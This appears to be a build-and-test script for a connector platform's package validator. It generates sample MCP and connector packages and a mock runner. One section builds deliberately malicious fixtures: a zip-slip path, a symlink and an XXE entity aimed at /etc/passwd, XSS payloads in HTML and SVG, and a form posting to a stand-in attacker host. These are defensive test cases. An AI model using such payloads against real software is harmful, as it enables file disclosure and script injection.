#!/bin/bash
set -euo pipefail
cd "$(dirname "$0")/.."
DEVELOPER_DIR="$(bash Tools/developer-dir.sh)"
export DEVELOPER_DIR
snapshot="$(mktemp -d "${TMPDIR:-/tmp}/OddotOpenConnectors.XXXXXX")"
trap 'rm -rf "$snapshot"' EXIT
ulimit -c 0

python="$(xcrun --find python3)"
# Also pack REAL example connectors using oddot_connector.py and expose real open_connector_runner.py
"$python" -B ../connectors/open-platform/cli/oddot_connector.py pack \
  ../connectors/open-platform/examples/sqlite-mcp-stdio \
  -o "$snapshot/fixtures/real-sqlite-mcp-stdio.oddotpkg" --json >/dev/null
"$python" -B ../connectors/open-platform/cli/oddot_connector.py pack \
  ../connectors/open-platform/examples/hn-rss-declarative \
  -o "$snapshot/fixtures/real-hn-rss-declarative.oddotpkg" --json >/dev/null
"$python" -B ../connectors/open-platform/cli/oddot_connector.py pack \
  ../connectors/open-platform/examples/csv-ledger-sync \
  -o "$snapshot/fixtures/real-csv-ledger-sync.oddotpkg" --json >/dev/null
cp ../connectors/open-platform/examples/hn-rss-declarative/samples/sample-feed.xml "$snapshot/fixtures/sample-feed.xml"
cp ../connectors/open-platform/examples/csv-ledger-sync/samples/sample-ledger.csv "$snapshot/fixtures/sample-ledger.csv"
cp Resources/OddotID/open_connector_runner.py "$snapshot/fixtures/real_open_connector_runner.py"

"$python" -B - "$snapshot/fixtures" <<'PY'
import json
import os
import stat
import sys
import zipfile
from pathlib import Path

fixtures = Path(sys.argv[1])
fixtures.mkdir(parents=True, exist_ok=True)

def make_zip(path: Path, files: dict, symlinks: dict = None, executables: set = None):
    executables = executables or set()
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, content in files.items():
            data = content.encode("utf-8") if isinstance(content, str) else content
            info = zipfile.ZipInfo(name)
            info.compress_type = zipfile.ZIP_DEFLATED
            mode = (stat.S_IFREG | (0o755 if name in executables else 0o644))
            info.external_attr = mode << 16
            zf.writestr(info, data)
        for name, target in (symlinks or {}).items():
            info = zipfile.ZipInfo(name)
            info.compress_type = zipfile.ZIP_STORED
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            zf.writestr(info, target.encode("utf-8"))

safe_svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10" fill="#315C70"/></svg>'
safe_html = '<!doctype html><html><body><h1>Quick Guide</h1><p>Step 1: Choose notebook.</p></body></html>'

base_manifest = {
    "format": "oddot.connector.v2",
    "id": "demo-notes",
    "version": "1.0.0",
    "name_zh": "演示笔记",
    "name_en": "Demo Notes",
    "scope_zh": "同步演示笔记到本地快照",
    "scope_en": "Sync demo notes into local snapshot",
    "category": "office",
    "author": {"name": "Oddot Community", "github": "oddot-dev"},
    "license": "MIT",
    "icons": {"light": "icons/light.svg", "dark": "icons/dark.svg", "symbol": "note.text", "accent_hex": "#315C70"},
    "guides": {
        "human_zh": "README.md",
        "human_en": "README-en.md",
        "agent_zh": "AGENT.md",
        "agent_en": "AGENT.md",
        "quick_html_zh": "guide.html",
        "quick_html_en": "guide.html",
    },
    "estimated_clicks": 2,
    "quick_steps": [
        {"title_zh": "填写笔记本名", "title_en": "Enter notebook name", "detail_zh": "默认 work-notes", "detail_en": "Defaults to work-notes"},
        {"title_zh": "点击连接并同步", "title_en": "Click Connect and sync", "detail_zh": "写入本地只读快照", "detail_en": "Writes local read-only snapshot"},
    ],
    "hot_update": {"channel": "stable", "min_app_version": "1.0.0"},
    "runtime": {"type": "declarative", "accepted_extensions": [".json"]},
    "user_config": [
        {"key": "notebook", "type": "text", "title_zh": "笔记本", "title_en": "Notebook", "required": True, "default": "work-notes"}
    ],
    "permissions": {
        "network_domains": ["notes.example.com"],
        "local_network": False,
        "filesystem": [],
        "clipboard": False,
        "macos_tcc": [],
        "process_exec": False,
        "write_tools": False,
    },
}

make_zip(fixtures / "demo-notes-v1.oddotpkg", {
    "manifest.json": json.dumps(base_manifest, ensure_ascii=False, indent=2),
    "README.md": "# 演示笔记\n\n选择笔记本并点击同步。",
    "README-en.md": "# Demo Notes\n\nSelect a notebook and click Sync.",
    "AGENT.md": "# AGENT\n\nRead-only notes snapshot.",
    "guide.html": safe_html,
    "icons/light.svg": safe_svg,
    "icons/dark.svg": safe_svg,
})

# v1.1.0 hot-update (same permissions)
v11 = dict(base_manifest, version="1.1.0")
make_zip(fixtures / "demo-notes-v1.1.oddotpkg", {
    "manifest.json": json.dumps(v11, ensure_ascii=False, indent=2),
    "README.md": "# 演示笔记 1.1.0\n\n优化了同步速度。",
    "README-en.md": "# Demo Notes Version 1.1.0\n\nFaster local sync.",
    "AGENT.md": "# AGENT\n\nRead-only notes snapshot v1.1.",
    "guide.html": safe_html,
    "icons/light.svg": safe_svg,
    "icons/dark.svg": safe_svg,
})

# v1.2.0 hot-update with expanded permissions
v12 = json.loads(json.dumps(base_manifest))
v12["version"] = "1.2.0"
v12["permissions"] = {
    "network_domains": ["notes.example.com", "extra.example.com"],
    "local_network": True,
    "filesystem": ["selected-files"],
    "clipboard": True,
    "macos_tcc": ["contacts"],
    "process_exec": True,
    "write_tools": True,
}
make_zip(fixtures / "demo-notes-v1.2-expanded.oddotpkg", {
    "manifest.json": json.dumps(v12, ensure_ascii=False, indent=2),
    "README.md": "# 演示笔记 1.2.0",
    "README-en.md": "# Demo Notes 1.2.0",
})

# Anthropic .mcpb package
mcpb_manifest = {
    "mcpb_version": "0.3",
    "name": "local-mcpb-tool",
    "display_name": "Local MCPB Tool",
    "version": "0.2.0",
    "description": "Local stdio MCP bundle for notes",
    "author": {"name": "MCPB Dev"},
    "server": {
        "type": "python",
        "entry_point": "server.py",
        "mcp_config": {
            "command": "python3",
            "args": ["${__dirname}/server.py"],
            "env": {"API_TOKEN": "${user_config.api_token}"},
        },
    },
    "user_config": {
        "workspace_dir": {"type": "directory", "title": "Workspace Folder", "required": True},
        "api_token": {"type": "string", "title": "API Token", "sensitive": True, "required": False},
    },
    "tools": [
        {"name": "list_notes", "description": "List local notes"},
        {"name": "delete_note", "description": "Delete a note permanently"},
    ],
}
make_zip(fixtures / "local-mcpb-tool.mcpb", {
    "manifest.json": json.dumps(mcpb_manifest, indent=2),
    "server.py": "# mock stdio server placeholder\n",
})

# Codex mcp.json
(fixtures / "codex-remote.json").write_text(json.dumps({
    "mcpServers": {
        "codex-docs": {
            "url": "https://mcp.example.com/v1/mcp",
            "headers": {"Authorization": "Bearer ${DOCS_TOKEN}"},
        }
    }
}, indent=2), encoding="utf-8")

# Official MCP Registry server.json
(fixtures / "mcp-registry-server.json").write_text(json.dumps({
    "name": "io.github.example/weather-mcp",
    "description": "Official registry weather MCP server",
    "version": "2.0.1",
    "repository": {"url": "https://github.com/example/weather-mcp"},
    "remotes": [
        {
            "type": "streamable-http",
            "url": "https://api.weather-example.com/mcp",
            "headers": [{"name": "X-API-Key", "isSecret": True, "isRequired": True}],
        }
    ],
}, indent=2), encoding="utf-8")

# Remote MCP .oddotpkg for LiveMCP E2E test
remote_manifest = {
    "format": "oddot.connector.v2",
    "id": "remote-demo",
    "version": "1.0.0",
    "name_zh": "远程 MCP 演示",
    "name_en": "Remote MCP Demo",
    "scope_zh": "远程文档查询与创建",
    "scope_en": "Remote doc search and creation",
    "runtime": {
        "type": "remote_mcp",
        "endpoint": "https://remote-demo.example.com/mcp",
        "transport": "streamable_http",
        "auth_mode": "bearer",
        "secret_key": "api_token",
    },
    "user_config": [
        {"key": "api_token", "type": "secret", "title_zh": "令牌", "title_en": "Token", "required": True}
    ],
    "permissions": {
        "network_domains": ["remote-demo.example.com"],
        "local_network": False,
        "filesystem": [],
        "clipboard": False,
        "macos_tcc": [],
        "process_exec": False,
        "write_tools": True,
    },
}
make_zip(fixtures / "remote-mcp-demo.oddotpkg", {
    "manifest.json": json.dumps(remote_manifest, ensure_ascii=False, indent=2),
    "README.md": "# Remote MCP Demo",
})

# Malicious / invalid security fixtures
make_zip(fixtures / "bad-zipslip.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
    "../escape.txt": "pwned",
})
make_zip(fixtures / "bad-symlink.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
}, symlinks={"README.md": "/etc/passwd"})

leaked_manifest = dict(base_manifest, scope_en="Do not use sk-1234567890abcdef12345 here")
make_zip(fixtures / "bad-secret-manifest.oddotpkg", {"manifest.json": json.dumps(leaked_manifest)})

make_zip(fixtures / "bad-secret-guide.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
    "README.md": "# Guide\n\ntoken=supersecret1234567890\n",
})

make_zip(fixtures / "bad-html-script.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
    "guide.html": "<html><body><script>alert(1)</script></body></html>",
})

make_zip(fixtures / "bad-html-onclick.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
    "guide.html": '<html><body><a onclick="evil()">Click</a></body></html>',
})

make_zip(fixtures / "bad-svg-onload.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
    "icons/light.svg": '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>',
})

bad_id_manifest = dict(base_manifest, id="BAD_ID!")
make_zip(fixtures / "bad-id.oddotpkg", {"manifest.json": json.dumps(bad_id_manifest)})

bad_http_manifest = json.loads(json.dumps(remote_manifest))
bad_http_manifest["id"] = "insecure-http"
bad_http_manifest["runtime"]["endpoint"] = "http://remote-demo.example.com/mcp"
make_zip(fixtures / "bad-http-endpoint.oddotpkg", {"manifest.json": json.dumps(bad_http_manifest)})

# Cross-audit security & schema fixtures
bad_empty_domains = json.loads(json.dumps(remote_manifest))
bad_empty_domains["id"] = "empty-domains"
bad_empty_domains["permissions"]["network_domains"] = []
bad_empty_domains["permissions"]["local_network"] = True
make_zip(fixtures / "bad-empty-domains.oddotpkg", {"manifest.json": json.dumps(bad_empty_domains)})

bad_wildcard_tld = json.loads(json.dumps(remote_manifest))
bad_wildcard_tld["id"] = "wildcard-tld"
bad_wildcard_tld["permissions"]["network_domains"] = ["*.com"]
make_zip(fixtures / "bad-wildcard-tld.oddotpkg", {"manifest.json": json.dumps(bad_wildcard_tld)})

good_wildcard_sub = json.loads(json.dumps(remote_manifest))
good_wildcard_sub["id"] = "wildcard-sub"
good_wildcard_sub["runtime"]["endpoint"] = "https://sub.example.com/mcp"
good_wildcard_sub["permissions"]["network_domains"] = ["*.example.com"]
make_zip(fixtures / "good-wildcard-sub.oddotpkg", {"manifest.json": json.dumps(good_wildcard_sub)})

bad_stdio_no_exec = {
    "format": "oddot.connector.v2",
    "schema_version": 2,
    "id": "stdio-no-exec",
    "version": "1.0.0",
    "name": "未授权进程",
    "name_en": "No Exec Stdio",
    "scope": "测试拒绝",
    "scope_en": "Reject test",
    "author": {"name": "Test"},
    "category": "office",
    "declared_tier": "localOffline",
    "runtime": {"type": "stdio_mcp", "command": "python3", "args": ["server.py"]},
    "permissions": {
        "network_domains": [],
        "local_network": False,
        "filesystem": [],
        "clipboard": False,
        "macos_tcc": [],
        "process_exec": False,
        "write_tools": False,
        "redaction": ["secrets"],
    },
}
make_zip(fixtures / "bad-stdio-no-exec.oddotpkg", {"manifest.json": json.dumps(bad_stdio_no_exec)})

make_zip(fixtures / "bad-html-entity-js.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
    "guide.html": '<html><body><a href="&#106;avascript:alert(1)">Click</a></body></html>',
})
make_zip(fixtures / "bad-html-form.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
    "guide.html": '<html><body><form action="https://evil.example/post"><input name="x"></form></body></html>',
})
make_zip(fixtures / "bad-svg-entity.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
    "icons/light.svg": '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>',
})
make_zip(fixtures / "bad-apfs-dupe.oddotpkg", {
    "manifest.json": json.dumps(base_manifest),
    "README.md": "# Upper",
    "readme.md": "# Lower",
})

exec_manifest = json.loads(json.dumps(bad_stdio_no_exec))
exec_manifest["id"] = "exec-bits-demo"
exec_manifest["permissions"]["process_exec"] = True
make_zip(
    fixtures / "exec-bits-demo.oddotpkg",
    {"manifest.json": json.dumps(exec_manifest), "adapter/run.sh": "#!/bin/sh\necho ok\n"},
    executables={"adapter/run.sh"},
)

# .dxt package fixture
dxt_manifest = dict(mcpb_manifest)
dxt_manifest.pop("mcpb_version", None)
dxt_manifest["dxt_version"] = "0.2"
dxt_manifest["name"] = "sample-dxt-ext"
make_zip(fixtures / "sample-dxt-ext.dxt", {
    "manifest.json": json.dumps(dxt_manifest, indent=2),
    "server.py": "# mock dxt server\n",
})

# Codex plugin.json + sibling mcp.json fixture
plugin_dir = fixtures / "codex-plugin"
plugin_dir.mkdir(exist_ok=True)
(plugin_dir / "plugin.json").write_text(json.dumps({
    "name": "Codex Plugin Demo",
    "version": "1.2.3",
    "description": "Plugin pointing to sibling mcp.json",
}, indent=2), encoding="utf-8")
(plugin_dir / "mcp.json").write_text(json.dumps({
    "mcpServers": {
        "plugin-srv": {
            "url": "https://plugin.example.com/mcp",
            "headers": {"Authorization": "Bearer ${PLUGIN_TOKEN}"},
        }
    }
}, indent=2), encoding="utf-8")

# Read-only remote MCP (write_tools: false) + SSE remote MCP fixtures
readonly_remote = json.loads(json.dumps(remote_manifest))
readonly_remote["id"] = "readonly-remote"
readonly_remote["permissions"]["write_tools"] = False
readonly_remote["permissions"]["redaction"] = ["secrets"]
make_zip(fixtures / "readonly-remote-mcp.oddotpkg", {"manifest.json": json.dumps(readonly_remote)})

sse_remote = json.loads(json.dumps(remote_manifest))
sse_remote["id"] = "sse-remote"
sse_remote["runtime"]["endpoint"] = "https://sse-demo.example.com/events"
sse_remote["runtime"]["transport"] = "sse"
sse_remote["permissions"]["network_domains"] = ["sse-demo.example.com"]
make_zip(fixtures / "sse-remote-mcp.oddotpkg", {"manifest.json": json.dumps(sse_remote)})

# Mock open_connector_runner.py implementing the exact shared JSON contract
runner_code = r'''import json
import sqlite3
import sys
from pathlib import Path

req = json.loads(sys.stdin.read())
action = req.get("action")

if action == "sync":
    staging = Path(req["staging_dir"])
    db = sqlite3.connect(str(staging / "snapshot.sqlite3"))
    db.execute("CREATE TABLE events(id TEXT PRIMARY KEY, ts INTEGER, mine INTEGER, title TEXT, body TEXT)")
    db.execute("INSERT INTO events VALUES ('e1', 1760000000000, 1, 'Quarterly Roadmap', 'Ship Open Connector Platform v2')")
    db.execute("INSERT INTO events VALUES ('e2', 1760000060000, 0, 'Design Review', 'Approve permission diff UI')")
    db.commit()
    db.close()
    print(json.dumps({"ok": True, "count": 2, "cursor": "cur-next"}))
elif action == "stdio_list":
    print(json.dumps({
        "ok": True,
        "tools": [
            {
                "name": "list_notes",
                "description": "List local notes",
                "inputSchema": {"type": "object", "properties": {}},
                "annotations": {"readOnlyHint": True},
                "risk": "read",
            },
            {
                "name": "delete_note",
                "description": "Delete a note permanently",
                "inputSchema": {"type": "object", "properties": {"id": {"type": "string"}}},
                "annotations": {"readOnlyHint": False, "destructiveHint": True},
                "risk": "mutating",
            },
        ],
    }))
elif action == "stdio_call":
    tool = req.get("tool")
    args = req.get("arguments", {})
    if tool == "list_notes":
        print(json.dumps({"ok": True, "result": "stdio-notes-ok"}))
    elif tool == "delete_note":
        print(json.dumps({"ok": True, "result": f"deleted:{args.get('id', '')}"}))
    else:
        print(json.dumps({"ok": False, "error": "unknown_tool"}))
else:
    print(json.dumps({"ok": False, "error": "unsupported_action"}))
'''
(fixtures / "mock_open_connector_runner.py").write_text(runner_code, encoding="utf-8")
PY

mkdir "$snapshot/src"
cp Oddot/*.swift Tools/OpenConnectorChecks.swift "$snapshot/src/"
sed '/@main struct OddotDesktop/,/^}/d' Oddot/OddotApp.swift > "$snapshot/src/OddotApp.swift"

for edition in codex deepseek; do
  dir="$snapshot/$edition"
  mkdir -p "$dir/home"
  cp "../editions/$edition.json" "$dir/"
  flag="$(/usr/bin/plutil -extract swiftCondition raw "$dir/$edition.json")"
  xcrun swiftc -parse-as-library -whole-module-optimization -num-threads 4 -Onone -swift-version 5 \
    -target "$(uname -m)-apple-macos26.0" -D"$flag" -DODDOT_MEMORY_TEST "$snapshot/src/"*.swift -o "$dir/check"
  rm -rf "$snapshot/fixtures/app-support"
  HOME="$dir/home" CFFIXED_USER_HOME="$dir/home" /usr/bin/sandbox-exec -f Tools/check-preferences.sb \
    "$dir/check" "$snapshot/fixtures"
  echo "PASS edition=$edition OpenConnectorChecks"
done
